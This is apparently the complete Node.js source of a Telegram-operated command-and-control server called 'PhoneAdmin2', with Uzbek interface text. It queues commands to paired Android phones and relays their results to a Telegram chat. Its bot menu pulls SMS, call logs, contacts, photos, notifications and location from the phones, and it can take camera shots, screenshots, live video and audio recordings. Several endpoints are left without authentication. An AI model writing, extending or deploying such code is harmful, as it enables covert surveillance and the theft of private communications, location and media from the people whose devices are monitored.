const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const PORT = process.env.PORT || 10000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const RENDER_URL = process.env.RENDER_EXTERNAL_URL || 'https://phoneadmin2.onrender.com';

const devices = new Map();
const commands = new Map();
const results = new Map();

let bot = null;
let botReady = false;

function now() { return Date.now(); }
function makeToken() { return 'tok_' + Math.random().toString(36).slice(2) + now().toString(36); }
function findDeviceByToken(token) {
  if (!token) return null;
  for (const d of devices.values()) if (d.token === token) return d;
  return null;
}

app.get('/health', (req, res) => {
  res.status(200).json({ ok: true, bot: botReady ? 'running' : 'starting', devices: devices.size, ts: now() });
});

app.get('/', (req, res) => res.json({ ok: true, service: 'PhoneAdmin2', ts: now() }));

app.post('/api/pair', (req, res) => {
  try {
    const { model, android, deviceId } = req.body || {};
    const id = deviceId && String(deviceId).trim()
      ? String(deviceId).trim()
      : 'dev_' + now() + '_' + Math.random().toString(36).slice(2, 8);
    const token = makeToken();
    const existing = devices.get(id);
    devices.set(id, {
      deviceId: id, model: model || 'unknown', android: android || 'unknown',
      token, lastSeen: now(), online: true, createdAt: existing ? existing.createdAt : now()
    });
    console.log(`Pairing: ${id} ${model || ''} ${android || ''}`);
    res.json({ ok: true, deviceId: id, token });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/poll', (req, res) => {
  const auth = req.headers['authorization'] || '';
  const token = auth.replace(/^Bearer\s+/i, '').trim();
  const dev = findDeviceByToken(token);
  if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
  dev.lastSeen = now(); dev.online = true;

  const queue = commands.get(dev.deviceId) || [];
  const next = queue.shift() || null;
  if (queue.length) commands.set(dev.deviceId, queue); else commands.delete(dev.deviceId);

  if (!next) return res.json({ ok: true, command: '' });
  res.json({ ok: true, command: next.command, args: next.args || {}, chatId: next.chatId || null });
});

app.post('/api/report', async (req, res) => {
  try {
    const { token, result, chatId, mime } = req.body || {};
    const dev = findDeviceByToken(token);
    if (!dev) return res.status(401).json({ ok: false, error: 'unauthorized' });
    dev.lastSeen = now();

    const text = String(result || '');
    const list = results.get(dev.deviceId) || [];
    list.push({ result: text, mime: mime || null, createdAt: now() });
    if (list.length > 100) list.shift();
    results.set(dev.deviceId, list);

    if (bot && botReady && chatId) {
      await sendToTelegram(chatId, dev, text, mime);
    }
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

async function sendToTelegram(chatId, dev, text, mime) {
  const header = `📱 ${dev.deviceId} (${dev.model})`;
  const isMedia = mime && (mime.startsWith('image/') || mime.startsWith('audio/')) && text.startsWith('DATA:');

  if (isMedia) {
    try {
      const base64 = text.split(':').slice(2).join(':');
      const buffer = Buffer.from(base64, 'base64');
      if (mime.startsWith('image/')) {
        await bot.sendPhoto(chatId, buffer, { caption: header });
      } else {
        await bot.sendAudio(chatId, buffer, { caption: header });
      }
      return;
    } catch (e) {
      console.error('Media yuborish xato:', e.message);
    }
  }

  const preview = text.length > 3500 ? text.slice(0, 3500) + '\n...[qisqartirildi]' : text;
  await bot.sendMessage(chatId, `${header}\n──────────\n${preview}`);
}

app.get('/api/devices', (req, res) => {
  const list = [];
  for (const d of devices.values()) {
    list.push({
      deviceId: d.deviceId, model: d.model, android: d.android,
      online: d.online && (now() - d.lastSeen < 120000), lastSeen: d.lastSeen
    });
  }
  res.json({ ok: true, devices: list });
});

app.post('/api/command', (req, res) => {
  try {
    const { deviceId, command, args, chatId } = req.body || {};
    const dev = devices.get(String(deviceId));
    if (!dev) return res.status(404).json({ ok: false, error: 'device not found' });
    const queue = commands.get(dev.deviceId) || [];
    queue.push({ command: String(command || ''), args: args || {}, chatId: chatId || null, createdAt: now() });
    commands.set(dev.deviceId, queue);
    res.json({ ok: true, queued: queue.length });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/results/:deviceId', (req, res) => {
  res.json({ ok: true, results: results.get(req.params.deviceId) || [] });
});

function registerHandlers(b) {
  const mainMenu = {
    inline_keyboard: [
      [{ text: '📱 Qurilmalar', callback_data: 'menu:devices' }, { text: '🔄 Yangilash', callback_data: 'menu:refresh' }]
    ]
  };

  const deviceKeyboard = (list) => {
    const rows = list.slice(0, 8).map(d => ([{
      text: `${d.model} ${now() - d.lastSeen < 120000 ? '🟢' : '⚪'} (${d.deviceId.slice(-6)})`,
      callback_data: `sel:${d.deviceId}`
    }]));
    rows.push([{ text: '⬅️ Orqaga', callback_data: 'menu:main' }]);
    return { inline_keyboard: rows };
  };

  const commandKeyboard = (deviceId) => ({
    inline_keyboard: [
      [{ text: '⚡ Holat', callback_data: `run:${deviceId}:status` }, { text: '🔋 Batareya', callback_data: `run:${deviceId}:battery` }],
      [{ text: '💾 Xotira', callback_data: `run:${deviceId}:storage` }, { text: '🌐 Tarmoq', callback_data: `run:${deviceId}:network` }],
      [{ text: '📶 Wi-Fi', callback_data: `run:${deviceId}:wifi` }, { text: '📋 Ilovalar', callback_data: `run:${deviceId}:apps` }],
      [{ text: '📊 Faollik', callback_data: `run:${deviceId}:activity` }, { text: '📍 Joylashuv', callback_data: `run:${deviceId}:location` }],
      [{ text: '📞 Qo\'ng\'iroqlar', callback_data: `run:${deviceId}:calls` }, { text: '✉️ SMS', callback_data: `run:${deviceId}:sms` }],
      [{ text: '👥 Kontaktlar', callback_data: `run:${deviceId}:contacts` }, { text: '🖼 Rasmlar', callback_data: `run:${deviceId}:photos` }],
      [{ text: '🎬 Videolar', callback_data: `run:${deviceId}:videos` }, { text: '🔔 Bildirishnoma', callback_data: `run:${deviceId}:notifications` }],
      [{ text: '📷 Old kamera', callback_data: `run:${deviceId}:frontcam` }, { text: '📸 Orqa kamera', callback_data: `run:${deviceId}:backcam` }],
      [{ text: '🎥 Video oqim', callback_data: `run:${deviceId}:livevideo` }, { text: '🖼 Skrinshot', callback_data: `run:${deviceId}:screenshot` }],
      [{ text: '🎙 Ovoz yozish', callback_data: `run:${deviceId}:record` }, { text: '⏹ To\'xtatish', callback_data: `run:${deviceId}:stop_record` }],
      [{ text: '⬅️ Qurilmalar', callback_data: 'menu:devices' }]
    ]
  });

  b.onText(/\/start|\/menu/, (msg) => {
    b.sendMessage(msg.chat.id, '📱 PhoneAdmin menyu:', { reply_markup: mainMenu });
  });

  b.onText(/\/devices/, (msg) => {
    const list = Array.from(devices.values());
    if (!list.length) return b.sendMessage(msg.chat.id, 'Hozircha qurilma ulanmagan.');
    b.sendMessage(msg.chat.id, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
  });

  b.on('callback_query', (query) => {
    const data = query.data || '';
    const chatId = query.message.chat.id;
    b.answerCallbackQuery(query.id).catch(() => {});

    if (data === 'menu:main' || data === 'menu:refresh') {
      const list = Array.from(devices.values());
      return b.sendMessage(chatId, list.length ? `Qurilmalar (${list.length}):` : 'Qurilmalar yo\'q.', {
        reply_markup: list.length ? deviceKeyboard(list) : mainMenu
      });
    }
    if (data === 'menu:devices') {
      const list = Array.from(devices.values());
      if (!list.length) return b.sendMessage(chatId, 'Hozircha qurilma ulanmagan.');
      return b.sendMessage(chatId, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
    }
    if (data.startsWith('sel:')) {
      const deviceId = data.slice(4);
      const dev = devices.get(deviceId);
      if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
      return b.sendMessage(
        chatId,
        `📱 ${dev.deviceId}\nModel: ${dev.model}\nAndroid: ${dev.android}\nHolat: ${now() - dev.lastSeen < 120000 ? '🟢 online' : '⚪ offline'}`,
        { reply_markup: commandKeyboard(deviceId) }
      );
    }
    if (data.startsWith('run:')) {
      const parts = data.split(':');
      const deviceId = parts[1];
      const command = parts[2];
      const dev = devices.get(deviceId);
      if (!dev) return b.sendMessage(chatId, 'Qurilma topilmadi.');
      const queue = commands.get(deviceId) || [];
      queue.push({ command, args: {}, chatId, createdAt: now() });
      commands.set(deviceId, queue);
      return b.sendMessage(chatId, `⏳ ${command} → ${dev.model} navbatga qo'yildi`);
    }
  });

  b.on('polling_error', (err) => console.error('Polling xato:', err.code || err.message));
  b.on('error', (err) => console.error('Bot xato:', err.code || err.message));
}

async function startBot() {
  if (!BOT_TOKEN) { console.error('BOT_TOKEN env yo\'q'); return; }
  while (true) {
    try {
      console.log('Bot ishga tushmoqda...');
      bot = new TelegramBot(BOT_TOKEN, {
        polling: { interval: 2000, autoStart: true, params: { timeout: 30 } },
        request: { timeout: 45000 }
      });
      const me = await bot.getMe();
      console.log('Bot tayyor:', me.username);
      botReady = true;
      registerHandlers(bot);
      await new Promise(() => {});
    } catch (err) {
      botReady = false;
      console.error('Bot start xato:', err.code || err.message);
      if (bot) { try { await bot.stopPolling(); } catch (_) {} bot = null; }
    }
    console.log('5 soniyadan keyin qayta urinish...');
    await new Promise(r => setTimeout(r, 5000));
  }
}

setInterval(() => {
  const https = require('https');
  https.get(RENDER_URL + '/health', (res) => {
    console.log('Keep-alive:', res.statusCode);
  }).on('error', (e) => console.error('Keep-alive xato:', e.message));
}, 4 * 60 * 1000);

app.listen(PORT, '0.0.0.0', () => {
  console.log('PhoneAdmin backend ishlayapti: ' + PORT);
  setImmediate(() => startBot());
});
